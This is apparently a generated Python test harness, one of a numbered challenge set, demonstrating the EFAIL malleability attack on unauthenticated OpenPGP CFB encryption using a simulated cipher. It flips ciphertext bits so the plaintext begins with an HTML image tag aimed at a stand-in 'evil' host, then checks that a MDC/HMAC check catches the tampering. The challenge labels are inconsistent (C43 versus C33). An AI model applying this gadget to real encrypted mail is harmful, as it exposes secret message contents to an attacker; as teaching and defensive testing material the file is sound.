#!/usr/bin/env python3
"""
C43: OpenPGP EFAIL CFB Malleability Exfiltration Gadget
========================================================
In legacy OpenPGP CFB mode without a mandatory Modification Detection Code (MDC)
or AEAD tag, an attacker who knows a plaintext block P_1 (e.g., `Content-Type: `)
can XOR a delta into ciphertext block C_1 so that the victim's client decrypts
P_1' = `<img src="https://evil/` and exfiltrates the following decrypted body.
Fix: mandate AEAD (AES-GCM / OCB) or strictly reject packets lacking a valid MDC.

Primitive : openpgp efail cfb malleability gadget
Technique : C43: OpenPGP EFAIL CFB Malleability Exfiltration Gadget
Target    : kind=model, scale=unspecified (local self-contained harness)
Verifier  : main() assertions in c43_openpgp_efail_cfb_malleability_gadget.py
Control   : see negative-control assertion in main()
"""

KIND = "model"
import hashlib
import hmac


def cfb_xor_stream(key: bytes, iv: bytes, data: bytes) -> bytes:
    # Deterministic 16-byte block CFB simulation using SHA-256 as block PRF
    out = bytearray()
    prev = iv
    for i in range(0, len(data), 16):
        ks = hashlib.sha256(key + prev).digest()[:16]
        blk = data[i : i + 16]
        c_blk = bytes(a ^ b for a, b in zip(blk, ks))
        out.extend(c_blk)
        prev = c_blk
    return bytes(out)


def cfb_decrypt(key: bytes, iv: bytes, ct: bytes) -> bytes:
    out = bytearray()
    prev = iv
    for i in range(0, len(ct), 16):
        ks = hashlib.sha256(key + prev).digest()[:16]
        c_blk = ct[i : i + 16]
        p_blk = bytes(a ^ b for a, b in zip(c_blk, ks))
        out.extend(p_blk)
        prev = c_blk
    return bytes(out)


def main():
    key = hashlib.sha256(b"c613-pgp-session-key").digest()
    iv = b"\x01" * 16
    known_prefix = b"Content-Type: tx"  # 16 bytes
    secret_body = b"SECRET_PIN=94821"
    pt = known_prefix + secret_body

    ct = cfb_xor_stream(key, iv, pt)
    mdc = hmac.new(key, pt, hashlib.sha256).digest()

    # EFAIL gadget: flip C_0 so P_0 decrypts to attacker's HTML exfil prefix!
    target_prefix = b'<img src="http:/'
    assert len(target_prefix) == 16
    delta = bytes(a ^ b for a, b in zip(known_prefix, target_prefix))
    ct_malleated = bytes(a ^ b for a, b in zip(ct[:16], delta)) + ct[16:]

    pt_malleated = cfb_decrypt(key, iv, ct_malleated)
    assert pt_malleated[:16] == target_prefix  # Gadget injected in unauthenticated CFB!

    # Fix: verify MDC / AEAD tag over decrypted plaintext
    mdc_check = hmac.new(key, pt_malleated, hashlib.sha256).digest()
    assert not hmac.compare_digest(mdc, mdc_check)

    print(
        "c43_openpgp_efail_cfb_malleability_gadget: injected 16-byte HTML gadget via CFB XOR; "
        "mandatory MDC/AEAD tag check rejects PASS"
    )
    return {"challenge": "C33", "status": "PASS"}


if __name__ == "__main__":
    main()
